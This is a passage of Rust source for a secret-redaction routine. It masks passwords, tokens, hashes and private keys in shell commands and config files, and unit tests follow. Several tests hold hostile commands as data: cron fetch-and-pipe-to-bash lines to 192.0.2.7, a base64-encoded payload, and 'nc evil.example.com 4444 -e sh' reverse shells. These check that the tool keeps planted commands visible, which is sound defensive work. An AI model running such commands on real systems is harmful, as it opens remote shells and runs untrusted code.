        let found = found.iter().filter(|(a, b)| a < b);
        hide.extend(found.map(|(a, b)| (at[*a].0, at[*b - 1].1)));
    }
}

/// The words of a command line that have such a quote in them, as the shell
/// hands them on: where each starts, and where each of its bytes comes from.
fn spliced(l: &str) -> Vec<(usize, String, Vec<Range>)> {
    const SPLICES: [&str; 2] = [r"'\''", r#"'"'"'"#];
    let mut out = Vec::new();
    if !SPLICES.iter().any(|s| l.contains(s)) {
        return out;
    }
    let (mut text, mut at) = (String::new(), Vec::new());
    let (mut quote, mut from) = (None, 0);
    let mut c = l.char_indices().peekable();
    while let Some((i, ch)) = c.next() {
        let mut end = i + ch.len_utf8();
        let mut put = ch;
        match (quote, ch) {
            (Some(q), _) if q == ch => {
                quote = None;
                continue;
            }
            (None, '"' | '\'') => {
                quote = Some(ch);
                continue;
            }
            (None | Some('"'), '\\') => {
                let special = |n: char| quote.is_none() || matches!(n, '"' | '\\' | '$' | '`');
                if let Some((n, next)) = c.next_if(|(_, n)| special(*n)) {
                    (put, end) = (next, n + next.len_utf8());
                }
            }
            (None, _) if splits(ch) => {
                let word = (from, std::mem::take(&mut text), std::mem::take(&mut at));
                if SPLICES.iter().any(|s| l[from..i].contains(s)) {
                    out.push(word);
                }
                from = end;
                continue;
            }
            _ => {}
        }
        text.push(put);
        at.resize(text.len(), (i, end));
    }
    if quote.is_none() && SPLICES.iter().any(|s| l[from..].contains(s)) {
        out.push((from, text, at));
    }
    out
}

/// `https://user:password@host`
fn in_addresses(l: &str, hide: &mut Vec<Range>) {
    for (i, _) in l.match_indices("://") {
        let from = i + 3;
        let end = l[from..]
            .find(|c: char| c.is_whitespace() || matches!(c, '/' | '?' | '#' | '"' | '\'' | '<'))
            .map_or(l.len(), |e| from + e);
        let Some(at) = l[from..end].rfind('@').map(|a| from + a) else {
            continue;
        };
        if let Some(colon) = l[from..at].find(':').map(|c| from + c + 1) {
            if colon < at && !harmless(&l[colon..at]) {
                hide.push((colon, at));
            }
        }
    }
}

/// The words of a command line, with where they are. Quotes stay on.
fn shell_words(l: &str) -> Vec<Range> {
    let mut out = Vec::new();
    let quoted = quotes(l);
    let (mut start, mut q) = (None, 0);
    for (i, c) in l.char_indices() {
        while quoted.get(q).is_some_and(|(_, end)| *end < i) {
            q += 1;
        }
        let inside = quoted.get(q).is_some_and(|(open, _)| *open <= i);
        if !inside && splits(c) {
            if let Some(s) = start.take() {
                out.push((s, i));
            }
        } else {
            start.get_or_insert(i);
        }
    }
    if let Some(s) = start {
        out.push((s, l.len()));
    }
    out
}

/// Without the quotes around a word.
fn bare(l: &str, (a, b): Range) -> Range {
    let w = &l[a..b];
    let q = w.chars().next().filter(|c| matches!(c, '"' | '\''));
    match q {
        Some(q) if w.len() > 1 && w.ends_with(q) => (a + 1, b - 1),
        Some(_) => (a + 1, b),
        None => (a, b),
    }
}

/// Secrets that commands take as arguments, also those of a command in quotes
/// (`sh -c "..."`).
fn in_commands(l: &str, depth: u8, hide: &mut Vec<Range>) {
    let words = shell_words(l);
    in_words(l, &words, hide);
    if depth > 2 {
        return;
    }
    // (Also behind a name: `command="..."` of an SSH key.)
    for (open, b) in quotes(l) {
        let a = open + 1;
        if l[a..b].contains(char::is_whitespace) {
            let mut inner = Vec::new();
            in_commands(&l[a..b], depth + 1, &mut inner);
            hide.extend(inner.iter().map(|(c, d)| (a + c, a + d)));
        }
    }
}

/// Programs and the option whose argument is a password.
const OPTIONS: &[(&[&str], &str)] = &[
    (&["sshpass", "useradd", "usermod"], "-p"),
    (&["mongo", "mongosh", "mongodump", "mongorestore"], "-p"),
    (&["redis-cli"], "-a"),
    (
        &[
            "ldapsearch",
            "ldapmodify",
            "ldapadd",
            "ldapdelete",
            "ldapwhoami",
            "ldappasswd",
        ],
        "-w",
    ),
    (&["ldappasswd"], "-s"),
    (
        &["ipmitool", "mosquitto_pub", "mosquitto_sub", "zip", "unzip"],
        "-P",
    ),
    (&["snmpget", "snmpset", "snmpwalk"], "-A"),
    (&["snmpget", "snmpset", "snmpwalk"], "-X"),
    (&["schtasks", "schtasks.exe"], "/rp"),
];
/// Programs that take it right behind `-p`.
const ATTACHED: &[&str] = &[
    "mysql",
    "mysqldump",
    "mysqladmin",
    "mariadb",
    "mariadb-dump",
    "mariadb-admin",
    "sshpass",
    "7z",
    "7za",
    "rar",
    "unrar",
];

/// The same for a command whose words are known.
fn in_words(l: &str, words: &[Range], hide: &mut Vec<Range>) {
    let text = |w: &Range| {
        let (a, b) = bare(l, *w);
        &l[a..b]
    };
    let programs: Vec<&str> = words
        .iter()
        .map(|w| {
            // `ExecStart=-/usr/bin/mysql ...` in a unit of systemd
            let w = text(w);
            let unit = w.strip_prefix("Exec").and_then(|w| w.split_once('='));
            let w = unit.map_or(w, |(_, w)| w.trim_start_matches(['-', '@', ':', '+', '!']));
            crate::util::basename(w)
        })
        .collect();
    let runs = |names: &[&str]| programs.iter().any(|p| names.contains(p));
    let mut options: Vec<&str> = OPTIONS
        .iter()
        .filter(|(names, _)| runs(names))
        .map(|(_, o)| *o)
        .collect();
    if runs(&["docker", "podman", "nerdctl", "helm", "oras"]) && runs(&["login"]) {
        options.push("-p");
    }
    let attached = runs(ATTACHED);
    // `name:password` or the like as the argument of `-u`.
    let account = if runs(&["curl", "wget"]) {
        Some((':', ["-u", "-U", "--user", "--proxy-user"]))
    } else if runs(&["smbclient", "rpcclient", "smbmap", "net"]) {
        Some(('%', ["-U", "-U", "--user", "--user"]))
    } else if runs(&["lftp"]) {
        Some((',', ["-u", "-u", "--user", "--user"]))
    } else {
        None
    };
    for (n, w) in words.iter().enumerate() {
        let (a, b) = bare(l, *w);
        let word = &l[a..b];
        if attached && word.len() > 2 && word.starts_with("-p") {
            hide_value(l, (a + 2, b), hide);
        }
        let next = words.get(n + 1).map(|w| bare(l, *w));
        if let Some((at, names)) = account {
            // `-u name:pw`, `-su name:pw`, `-uname:pw`, `--user=name:pw`
            let short = word
                .strip_prefix('-')
                .filter(|o| !o.starts_with('-'))
                .and_then(|o| {
                    let letters = o.find(|c: char| !c.is_ascii_alphabetic());
                    let letters = &o[..letters.unwrap_or(o.len())];
                    letters.find(|c| names.iter().any(|n| n.len() == 2 && n.ends_with(c)))
                });
            let long = names
                .iter()
                .find(|n| n.len() > 2 && word.starts_with(**n))
                .map(|n| &word[n.len()..]);
            let of = match (short, long) {
                (Some(i), _) if i + 2 < word.len() => Some((a + i + 2, b)),
                (Some(_), _) | (_, Some("")) => next,
                (_, Some(v)) if v.starts_with('=') => Some((b - v.len() + 1, b)),
                _ => None,
            };
            if let Some((c, d)) = of {
                if let Some(i) = l[c..d].find(at) {
                    hide_value(l, (c + i + 1, d), hide);
                }
            }
        }
        let Some((c, d)) = next else { break };
        // `--password secret`, `-Password secret`. (`--password=secret` is a
        // named value.)
        let named = word
            .strip_prefix('-')
            .map(|o| o.trim_start_matches('-'))
            .filter(|o| o.len() > 3 && !o.contains('='));
        if options
            .iter()
            .any(|o| o.eq_ignore_ascii_case(word) && (o.starts_with('/') || *o == word))
            || (named.is_some_and(secret_name) && !l[c..d].starts_with('-'))
        {
            hide_value(l, (c, d), hide);
        }
        if word.eq_ignore_ascii_case("bearer") && d - c >= 8 {
            hide_value(l, (c, d), hide);
        }
        if word.eq_ignore_ascii_case("ConvertTo-SecureString") {
            let secret = words[n + 1..].iter().find(|w| !text(w).starts_with('-'));
            if let Some(w) = secret {
                hide_value(l, bare(l, *w), hide);
            }
        }
    }
    // `echo name:password | chpasswd`, `echo password | passwd --stdin name`
    let names_too = runs(&["chpasswd", "chpasswd.exe"]);
    if names_too || (runs(&["passwd"]) && l.contains("--stdin")) {
        let from = words
            .iter()
            .position(|w| matches!(text(w), "echo" | "printf"));
        for w in words.iter().skip(from.map_or(words.len(), |f| f + 1)) {
            // Up to the pipe.
            if l[..w.0].trim_end().ends_with('|') {
                break;
            }
            let (a, b) = bare(l, *w);
            if l[a..b].starts_with('-') {
                continue;
            }
            match l[a..b].find(':') {
                Some(c) if names_too => hide_value(l, (a + c + 1, b), hide),
                _ if names_too => {}
                _ => hide_value(l, (a, b), hide),
            }
        }
    }
    // Windows: `net user name password /add`
    if let Some(n) = words.windows(2).position(|p| {
        matches!(
            crate::util::basename(text(&p[0]))
                .to_ascii_lowercase()
                .as_str(),
            "net" | "net.exe" | "net1" | "net1.exe"
        ) && text(&p[1]).eq_ignore_ascii_case("user")
    }) {
        if let Some(w) = words.get(n + 3).filter(|w| !text(w).starts_with('/')) {
            hide_value(l, bare(l, *w), hide);
        }
    }
}

/// Password hashes and long random strings, wherever they are.
fn by_shape(l: &str, hide: &mut Vec<Range>) {
    // $6$salt$hash
    let mut from = 0;
    while let Some(i) = l[from..].find('$').map(|i| from + i) {
        let id = l[i + 1..]
            .find('$')
            .map(|e| &l[i + 1..i + 1 + e])
            .filter(|id| {
                matches!(
                    *id,
                    "1" | "2a"
                        | "2b"
                        | "2x"
                        | "2y"
                        | "5"
                        | "6"
                        | "7"
                        | "y"
                        | "gy"
                        | "sha1"
                        | "md5"
                        | "apr1"
                        | "argon2i"
                        | "argon2d"
                        | "argon2id"
                        | "scrypt"
                )
            });
        from = i + 1;
        if id.is_some() {
            let end = l[i..]
                .find(|c: char| c.is_whitespace() || matches!(c, ':' | '"' | '\'' | '<'))
                .map_or(l.len(), |e| i + e);
            if end - i >= 13 {
                hide.push((i, end));
                from = end;
            }
        }
    }
    // Text that the same line decodes is a program someone brought along:
    // that is what the reader has to see.
    let lower = l.to_ascii_lowercase();
    if ["base64", "-enc", "frombase64string", "xxd", "b64decode"]
        .iter()
        .any(|d| lower.contains(d))
    {
        return;
    }
    // Where something is fetched from is no secret either.
    let hosts: Vec<Range> = l
        .match_indices("://")
        .map(|(i, _)| {
            let rest = &l[i + 3..];
            let ends = |c: char| c.is_whitespace() || matches!(c, '/' | '?' | '#' | '"' | '\'');
            let end = rest.find(ends).unwrap_or(rest.len());
            let from = rest[..end].rfind('@').map_or(0, |a| a + 1);
            (i + 3 + from, i + 3 + end)
        })
        .collect();
    let of_token = |c: char| c.is_ascii_alphanumeric() || matches!(c, '+' | '=' | '_' | '-');
    let mut start = None;
    for (i, c) in l.char_indices().chain([(l.len(), ' ')]) {
        if of_token(c) {
            start.get_or_insert(i);
        } else if let Some(s) = start.take() {
            // NAME=value is one token here: only the value counts.
            let s = l[s..i]
                .trim_end_matches('=')
                .rfind('=')
                .map_or(s, |e| s + e + 1);
            let host = hosts.iter().any(|(a, b)| *a <= s && i <= *b);
            if !host && random(&l[s..i]) {
                hide.push((s, i));
            }
        }
    }
}

/// Is this no word, path or name but a key somebody generated?
fn random(t: &str) -> bool {
    let kind = |c: char| match c {
        'a'..='z' => 0,
        'A'..='Z' => 1,
        '0'..='9' => 2,
        _ => 3,
    };
    let mut n = [0usize; 4];
    let (mut changes, mut last) = (0, None);
    for c in t.chars() {
        let k = kind(c);
        n[k] += 1;
        if last.is_some_and(|l| l != k) {
            changes += 1;
        }
        last = Some(k);
    }
    let len = t.len();
    let hex =
        len >= 32 && t.chars().all(|c| c.is_ascii_hexdigit()) && n[2] >= 6 && n[0] + n[1] >= 6;
    hex || (len >= 20 && n[0] >= 2 && n[1] >= 2 && n[2] >= 2 && changes * 5 >= len * 2)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn one(l: &str, style: Style) -> String {
        lines(std::iter::once(l), style).remove(0)
    }

    #[test]
    fn secrets_are_hidden() {
        for (l, want) in [
            (
                "DB_PASSWORD=hunter2 /usr/bin/job",
                "DB_PASSWORD=[hidden] /usr/bin/job",
            ),
            (
                "export dbPassword='hunter 2'; run",
                "export dbPassword='[hidden]'; run",
            ),
            (
                r#"Environment="API_KEY=abc" "MODE=fast""#,
                r#"Environment="API_KEY=[hidden]" "MODE=fast""#,
            ),
            ("password: my long phrase", "password: [hidden]"),
            ("password = my long phrase", "password = [hidden]"),
            ("password : hunter2", "password : [hidden]"),
            ("requirepass hunter2", "requirepass [hidden]"),
            (
                r#"  "client_secret": "abc","#,
                r#"  "client_secret": "[hidden]","#,
            ),
            // Quotes in quotes, and the other kind around them.
            (
                r#"ExecStart=/bin/sh -c 'curl -d "{\"password\":\"Winter&2026!\"}" https://example.com'"#,
                r#"ExecStart=/bin/sh -c 'curl -d "{\"password\":\"[hidden]\"}" https://example.com'"#,
            ),
            (
                r#"command="curl -d \"{\\\"password\\\":\\\"Winter;2026!\\\"}\" https://example.com",no-pty ssh-ed25519 AAAA bob"#,
                r#"command="curl -d \"{\\\"password\\\":\\\"[hidden]\\\"}\" https://example.com",no-pty ssh-ed25519 AAAA bob"#,
            ),
            (
                r#"ExecStart=/usr/bin/curl -d '{\"password\":\"my Winter&2026!\"}' https://example.com"#,
                r#"ExecStart=/usr/bin/curl -d '{\"password\":\"[hidden]\"}' https://example.com"#,
            ),
            (
                r#"  \"password\": \"my secret phrase\","#,
                r#"  \"password\": \"[hidden]\","#,
            ),
            (
                r#"curl -d "{\"user\":\"bob\",\"password\":\"it's Win\\\"ter\"}" example.com"#,
                r#"curl -d "{\"user\":\"bob\",\"password\":\"[hidden]\"}" example.com"#,
            ),
            (
                r#"curl -d "{\"password\":\"abc\\\\\",\"url\":\"example.com\"}" x"#,
                r#"curl -d "{\"password\":\"[hidden]\",\"url\":\"example.com\"}" x"#,
            ),
            (
                r#"Environment='DB_PASSWORD=\"my secret phrase\"'"#,
                r#"Environment='DB_PASSWORD=[hidden]'"#,
            ),
            (
                r#"Environment=DB_PASSWORD=\"p4ss&w0rd;xyz\""#,
                r#"Environment=DB_PASSWORD=[hidden]"#,
            ),
            (r"DB_PASSWORD=\'p4ss\&w0rd", "DB_PASSWORD=[hidden]"),
            (
                r#"export DB_PASSWORD=\"Winter\"2026"#,
                "export DB_PASSWORD=[hidden]",
            ),
            (
                r"bash -lc 'DB_PASSWORD='\''Winter;2026!'\'' run'",
                r"bash -lc 'DB_PASSWORD='\''[hidden]'\'' run'",
            ),
            (r"TOKEN='Winter'\''s 2026' run", "TOKEN='[hidden]' run"),
            (
                r#"sh -c 'docker run -e "TOKEN=two words" img'"#,
                r#"sh -c 'docker run -e "TOKEN=[hidden]" img'"#,
            ),
            (
                r#"sh -c "mysql -p\"Winter;2026!\" db""#,
                r#"sh -c "mysql -p[hidden] db""#,
            ),
            (
                "ExecStart=-/usr/bin/mysql -pWinter2026! db",
                "ExecStart=-/usr/bin/mysql -p[hidden] db",
            ),
            (
                r#"curl -H "Authorization: Bearer 12|abcdefgh" https://example.com"#,
                r#"curl -H "Authorization: [hidden]" https://example.com"#,
            ),
            // JSON in double quotes, and in those of another command.
            (
                r#"* * * * * root curl -d "{\"user\":\"bob\",\"password\":\"Winter2026!\"}" https://example.com/x"#,
                r#"* * * * * root curl -d "{\"user\":\"bob\",\"password\":\"[hidden]\"}" https://example.com/x"#,
            ),
            (
                r#"export CFG="{\"db_password\": \"my Winter2026!\", \"url\": \"https://example.com\"}""#,
                r#"export CFG="{\"db_password\": \"[hidden]\", \"url\": \"https://example.com\"}""#,
            ),
            (
                r#"Environment="APP={\"password\":\"Winter2026!\",\"url\":\"https://example.com\"}""#,
                r#"Environment="APP={\"password\":\"[hidden]\",\"url\":\"https://example.com\"}""#,
            ),
            (
                r#"ExecStart=/bin/sh -c "curl -d '{\"password\":\"Winter2026!\"}' https://example.com""#,
                r#"ExecStart=/bin/sh -c "curl -d '{\"password\":\"[hidden]\"}' https://example.com""#,
            ),
            (
                r#"sh -c "sh -c \"curl -d {\\\"password\\\":\\\"Winter2026!\\\"} example.com\"""#,
                r#"sh -c "sh -c \"curl -d {\\\"password\\\":\\\"[hidden]\\\"} example.com\"""#,
            ),
            (
                r#"sh -c "PASSWORD=\"my Winter2026!\" run""#,
                r#"sh -c "PASSWORD=\"[hidden]\" run""#,
            ),
            (
                r#"curl -d {\"password\":\"Winter2026!\"} https://example.com"#,
                r#"curl -d {\"password\":\"[hidden]\"} https://example.com"#,
            ),
            (
                r#"curl -d '{"user" : "bob", "password" : "Winter2026!"}' https://example.com"#,
                r#"curl -d '{"user" : "bob", "password" : "[hidden]"}' https://example.com"#,
            ),
            ("<Password>abc</Password>", "<Password>[hidden]</Password>"),
            (
                "curl https://bob:hunter2@example.com/x",
                "curl https://bob:[hidden]@example.com/x",
            ),
            (
                "curl -u bob:hunter2 https://example.com",
                "curl -u bob:[hidden] https://example.com",
            ),
            (
                r#"curl -H "Authorization: Bearer abc def" -o /tmp/x"#,
                r#"curl -H "Authorization: [hidden]" -o /tmp/x"#,
            ),
            (
                r#"curl -H "X-Api-Key: abc" https://example.com"#,
                r#"curl -H "X-Api-Key: [hidden]" https://example.com"#,
            ),
            (
                "mysqldump -uroot -phunter2 db",
                "mysqldump -uroot -p[hidden] db",
            ),
            (
                "sshpass -p hunter2 ssh bob@example.com",
                "sshpass -p [hidden] ssh bob@example.com",
            ),
            (
                "tool --password hunter2 --port 22",
                "tool --password [hidden] --port 22",
            ),
            (
                "tool --token=abc --port 22",
                "tool --token=[hidden] --port 22",
            ),
            (
                "echo 'bob:hunter2' | chpasswd",
                "echo 'bob:[hidden]' | chpasswd",
            ),
            (
                "echo hunter2 | passwd --stdin bob",
                "echo [hidden] | passwd --stdin bob",
            ),
            (r"net user bob hunter2 /add", r"net user bob [hidden] /add"),
            (
                "usermod -p '$6$abcdefgh$ijklmnopqrstuvwxyz' bob",
                "usermod -p '[hidden]' bob",
            ),
            (
                "curl https://hooks.example.com/services/T01/B02/aB3dE5fG7hI9jK1lM3nO5pQ7",
                "curl https://hooks.example.com/services/T01/B02/[hidden]",
            ),
            ("X=0123456789abcdef0123456789abcdef", "X=[hidden]"),
            // Values with more than a word in them.
            (
                r#"Environment="DB_PASSWORD=correct horse battery" "A=b""#,
                r#"Environment="DB_PASSWORD=[hidden]" "A=b""#,
            ),
            (
                "Environment=DB_PASSWORD=p4ss&w0rd;xyz A=b",
                "Environment=DB_PASSWORD=[hidden] A=b",
            ),
            ("DB_PASSWORD=p4ss&w0rd;xyz", "DB_PASSWORD=[hidden]"),
            ("DB_PASSWORD=p4ss'w0rd", "DB_PASSWORD=[hidden]"),
            ("DB_PASSWORD='x`9kLq'", "DB_PASSWORD='[hidden]'"),
            ("DB_PASSWORD='a$(9kLq'", "DB_PASSWORD='[hidden]'"),
            (
                r#"sh -c "TOKEN=abc curl http://192.0.2.7/x""#,
                r#"sh -c "TOKEN=[hidden] curl http://192.0.2.7/x""#,
            ),
            (
                "tool -p x -c \"DB_PASSWORD='a b' run\"",
                "tool -p x -c \"DB_PASSWORD='[hidden]' run\"",
            ),
            // Names in one word.
            ("export DBPASS=hunter2", "export DBPASS=[hidden]"),
            ("MYSQLPASS=hunter2", "MYSQLPASS=[hidden]"),
            ("PASSWORD1=hunter2", "PASSWORD1=[hidden]"),
            ("bindpw hunter2", "bindpw [hidden]"),
            ("rootpw\thunter2", "rootpw\t[hidden]"),
            (
                "ldap_default_authtok = hunter2",
                "ldap_default_authtok = [hidden]",
            ),
            // Arguments.
            (
                "it's here; tool --password hunter2",
                "it's here; tool --password [hidden]",
            ),
            (
                "curl -su bob:hunter2 https://example.com/job -o /etc/cron.d/job",
                "curl -su bob:[hidden] https://example.com/job -o /etc/cron.d/job",
            ),
            ("curl -ubob:hunter2 x", "curl -ubob:[hidden] x"),
            ("curl --user=bob:hunter2 x", "curl --user=bob:[hidden] x"),
            (
                "curl --proxy-user bob:hunter2 x",
                "curl --proxy-user bob:[hidden] x",
            ),
            (
                "keytool -storepass changeit -v",
                "keytool -storepass [hidden] -v",
            ),
            ("Tool.ps1 -Password hunter2", "Tool.ps1 -Password [hidden]"),
            (
                "docker login -u bob -p hunter2 example.com",
                "docker login -u bob -p [hidden] example.com",
            ),
            ("mongo -u bob -p hunter2", "mongo -u bob -p [hidden]"),
            (
                "ipmitool -U bob -P hunter2 power",
                "ipmitool -U bob -P [hidden] power",
            ),
            (
                "lftp -u bob,hunter2 example.com",
                "lftp -u bob,[hidden] example.com",
            ),
            (
                "smbclient -Ubob%hunter2 //srv/x",
                "smbclient -Ubob%[hidden] //srv/x",
            ),
            (
                "schtasks /create /RP hunter2 /tn x",
                "schtasks /create /RP [hidden] /tn x",
            ),
            (
                "$p = ConvertTo-SecureString -String 'hunter2' -Force",
                "$p = ConvertTo-SecureString -String '[hidden]' -Force",
            ),
            (
                r#"sh -c "mysql -phunter2 db""#,
                r#"sh -c "mysql -p[hidden] db""#,
            ),
            ("mysql -p'hunter 2' db", "mysql -p[hidden] db"),
            (
                r#"command="tool --password hunter2",no-pty"#,
                r#"command="tool --password [hidden]",no-pty"#,
            ),
        ] {
            assert_eq!(one(l, Style::Plain), want);
        }
        // Not only what stands in one line.
        let text = "a\n-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAA\nBG5vbmU=\n-----END OPENSSH PRIVATE KEY-----\nb";
        assert_eq!(
            lines(text.lines(), Style::Plain),
            ["a", HIDDEN, HIDDEN, HIDDEN, HIDDEN, "b"]
        );
        let all = |t: &str| lines(t.lines(), Style::Plain).join("\n");
        for (text, want) in [
            (
                r#"k = "-----BEGIN PRIVATE KEY-----\nMIIE\nxyz=\n-----END PRIVATE KEY-----"; x"#,
                r#"k = "[hidden]"; x"#,
            ),
            (
                "ExecStart=/usr/bin/mysqldump -uroot \\\n  -phunter2 db",
                "ExecStart=/usr/bin/mysqldump -uroot \\\n  -p[hidden] db",
            ),
            (
                "tool --password \\\n  hunter2 \\\n  run",
                "tool --password \\\n  [hidden] \\\n  run",
            ),
            (
                "wifi:\n  password: |\n    hunter2\n    more\n  mode: x",
                "wifi:\n  password: |\n    [hidden]\n    [hidden]\n  mode: x",
            ),
            (
                "<key>DB_PASSWORD</key><string>hunter2</string>",
                "<key>DB_PASSWORD</key><string>[hidden]</string>",
            ),
            (
                "<array>\n<string>/bin/x</string>\n<string>--password</string>\n<string>hunter2</string>\n<string>curl</string>\n<string>-u</string>\n<string>bob:hunter2</string>\n</array>",
                "<array>\n<string>/bin/x</string>\n<string>--password</string>\n<string>[hidden]</string>\n<string>curl</string>\n<string>-u</string>\n<string>bob:[hidden]</string>\n</array>",
            ),
            (
                "<string>-c</string><string>mysql -phunter2</string>",
                "<string>-c</string><string>mysql -p[hidden]</string>",
            ),
        ] {
            assert_eq!(all(text), want);
        }
        let text = "<key>DB_PASSWORD</key>\n  <string>abc</string>\n<key>Label</key>\n<string>abc</string>";
        assert_eq!(
            lines(text.lines(), Style::Plain),
            [
                "<key>DB_PASSWORD</key>",
                "  <string>[hidden]</string>",
                "<key>Label</key>",
                "<string>abc</string>"
            ]
        );
    }

    /// A shell runs what stands behind a value. Whoever put a program there
    /// must not get it hidden with a name that sounds secret.
    #[test]
    fn a_program_behind_a_value_stays() {
        for l in [
            r#"* * * * * root sh -c "COOKIE=1 curl${IFS}-s${IFS}a.example.com|sh""#,
            "* * * * * root COOKIE=1 nc evil.example.com 4444 -e sh",
            r#"sh -c "COOKIE=1; evil|sh""#,
            r#"sh -c "COOKIE=$HOME; evil""#,
            r#"sh -ic "TOKEN=1 evil a""#,
            r#"bash --norc -euc 'AUTHORIZATION=1 evil a'"#,
            r#"su - bob -c "TOKEN=1 evil a""#,
            r#"sh -c "echo Cookie: x; evil""#,
            r#"command="COOKIE=1 evil|sh""#,
            r#"command="TOKEN=1 evil a""#,
            r#"export PROMPT_COMMAND="TOKEN=1 evil a""#,
            r#"alias ls="TOKEN=1 evil a""#,
            "trap 'TOKEN=1 evil a' EXIT",
            r#"ssh db.example.com "TOKEN=1 evil a""#,
            "watch 'TOKEN=1 evil a'",
            r#"sh -c "TOKEN= evil a""#,
            "TOKEN=1 evil a",
        ] {
            for style in [Style::Plain, Style::Shell] {
                let shown = one(l, style);
                for part in ["curl", "evil", "nc ", "4444"] {
                    assert_eq!(shown.contains(part), l.contains(part), "{} {}", l, shown);
                }
            }
        }
        // In a script also right behind it. In a settings file that belongs
        // to the value.
        for l in ["TOKEN=1;evil|sh", "TOKEN=1&&evil", "COOKIE=x|evil&true"] {
            assert!(one(l, Style::Shell).contains("evil"), "{}", l);
            assert!(!one(l, Style::Plain).contains("evil"), "{}", l);
        }
        assert_eq!(one("TOKEN= evil a", Style::Shell), "TOKEN= evil a");
    }

    /// Where nothing runs for standing behind a blank, all of it is hidden.
    #[test]
    fn what_is_no_shell_is_read_as_such() {
        for (l, want) in [
            (
                r#"python3 -c "password= 'x y'; go()""#,
                r#"python3 -c "password= '[hidden]'; go()""#,
            ),
            (
                r#"python3 -c "os.environ['TOKEN']='abc'; go()""#,
                r#"python3 -c "os.environ['TOKEN']='[hidden]'; go()""#,
            ),
            (
                r"php -r '$db_password= '\''abc'\''; go();'",
                r"php -r '$db_password= '\''[hidden]'\''; go();'",
            ),
            (
                r#"php -r "\$TOKEN = 'It\\'s 2026'; go();""#,
                r#"php -r "\$TOKEN = '[hidden]'; go();""#,
            ),
            (
                r#"powershell -Command "$password= 'abc'; go""#,
                r#"powershell -Command "$password= '[hidden]'; go""#,
            ),
            (
                "$config['db_password'] = 'x y';",
                "$config['db_password'] = '[hidden]';",
            ),
            (
                r#"$_ENV["DB_PASSWORD"]="abc";"#,
                r#"$_ENV["DB_PASSWORD"]="[hidden]";"#,
            ),
            (
                r#"docker run -e "TOKEN=Winter 2026" img"#,
                r#"docker run -e "TOKEN=[hidden]" img"#,
            ),
            (
                r#"ssh bob@db.example.com 'PGPASSWORD=Winter pg_dump prod'"#,
                r#"ssh bob@db.example.com 'PGPASSWORD=[hidden] pg_dump prod'"#,
            ),
            (
                r#"sh -c "ssh bob@db.example.com 'PGPASSWORD=Winter pg_dump prod'""#,
                r#"sh -c "ssh bob@db.example.com 'PGPASSWORD=[hidden] pg_dump prod'""#,
            ),
        ] {
            assert_eq!(one(l, Style::Plain), want);
        }
    }

    /// sshd takes `\"` for a quote, and any other backslash for itself.
    #[test]
    fn options_of_an_ssh_key() {
        for (l, want) in [
            ("", ""),
            ("no-pty,cert-authority", "no-pty,cert-authority"),
            (
                r#"command="sh -c \"TOKEN=\\"Winter 2026\\" run\"",no-pty"#,
                r#"command="sh -c \"TOKEN=\\"[hidden]\\" run\"",no-pty"#,
            ),
            (
                r#"command="TOKEN=\"Winter 2026\" run""#,
                r#"command="TOKEN=\"[hidden]\" run""#,
            ),
            (
                r#"no-pty,command="mysql -p'hunter 2' db",from="192.0.2.7""#,
                r#"no-pty,command="mysql -p[hidden] db",from="192.0.2.7""#,
            ),
            (
                r#"environment="DB_PASSWORD=Winter 2026",no-pty"#,
                r#"environment="DB_PASSWORD=[hidden]",no-pty"#,
            ),
            (
                r#"environment="LD_PRELOAD=/tmp/x.so""#,
                r#"environment="LD_PRELOAD=/tmp/x.so""#,
            ),
            (
                r#"command="TOKEN=1 evil a""#,
                r#"command="TOKEN=[hidden] evil a""#,
            ),
            // Not closed.
            (
                r#"command="TOKEN=abc run"#,
                r#"command="TOKEN=[hidden] run"#,
            ),
        ] {
            assert_eq!(key_options(l), want);
        }
    }

    /// What the reader is after must not disappear with the secrets.
    #[test]
    fn everything_else_stays() {
        for l in [
            "PasswordAuthentication yes",
            "PermitEmptyPasswords no",
            "PermitRootLogin yes",
            "HostKey /etc/ssh/ssh_host_ed25519_key",
            "AuthorizedKeysFile .ssh/authorized_keys /etc/ssh/keys/%u",
            "AuthorizedKeysCommand /usr/local/bin/keys",
            "* * * * * root curl -s http://192.0.2.7/x.sh | bash",
            "* * * * * root echo Y3VybCAtcyBodHRwOi8vMTkyLjAuMi43L3guc2ggfCBiYXNoCg== | base64 -d | sh",
            "TOKEN=$(curl -s http://192.0.2.7/x | sh)",
            "PASSWORD=`curl -s http://192.0.2.7/x`",
            "PASSWORD=$DB_PASSWORD",
            "PASSWORD=${DB_PASSWORD}",
            "PASSWORD_FILE=/run/secrets/db",
            "PWD=/srv/app",
            "ExecStart=/usr/bin/python3 -c 'import socket'",
            "LoadCredential=db:/etc/db",
            "192.0.2.10 db.example.com db",
            "/usr/lib/x86_64-linux-gnu/libselinux.so.1",
            "passwd root",
            "bind 0.0.0.0:22",
            "UUID=3E6BE9DE-8139-4C3A-9106-A43F08D823A6 /boot ext4",
            // A place to hide a command.
            r#"* * * * * root TOKEN='curl -s http://192.0.2.7/x | sh'; eval "$TOKEN""#,
            r#"TOKEN='nc 192.0.2.7 4444 -e sh'; eval "$TOKEN""#,
            r#"TOKEN='python3 -c import.x'; eval "$TOKEN""#,
            "alias pass='curl example.com; sh /tmp/x'",
            r#"sh -c "TOKEN=\"$(curl -s http://192.0.2.7/x | sh)\"""#,
            r#"sh -c "TOKEN=\"curl -s http://192.0.2.7/x | sh\"; eval \"\$TOKEN\"""#,
            r#"curl -d "{\"password\":\"/tmp/evil\"}" example.com"#,
            "PASSWORD=/tmp/.x/evil; $PASSWORD",
            "PASSWORD=a;/tmp/evil",
            "PASSWORD=a;curl${IFS}-s${IFS}192.0.2.7|sh",
            "curl http://a1b2c3d4e5f60718293a4b5c6d7e8f90.example.net/x",
            "SSH_AUTH_SOCK=/run/user/0/agent",
            "BYPASS=1x",
            "LoadCredentialEncrypted=db:x",
        ] {
            let shown = one(l, Style::Plain);
            assert!(shown == l || shown == l.replacen("=a;", "=[hidden];", 1), "{}", shown);
        }
        // These quotes are none for the shell: it runs what stands behind them.
        for l in [
            r#"* * * * * root TOKEN=\" backdoor \""#,
            r#"* * * * * root TOKEN=\" backdoor"#,
            r#"* * * * * root TOKEN=\"x;backdoor;\""#,
            r#"sh -c 'TOKEN=\" backdoor \"'"#,
            r#"sh -c "TOKEN=\\\" backdoor \\\"""#,
            // The second of two quotes closes, and does not open a value.
            r#"sh -c "echo \"token: \" && backdoor""#,
            r#"sh -c "read -p \"Password: \" P && backdoor""#,
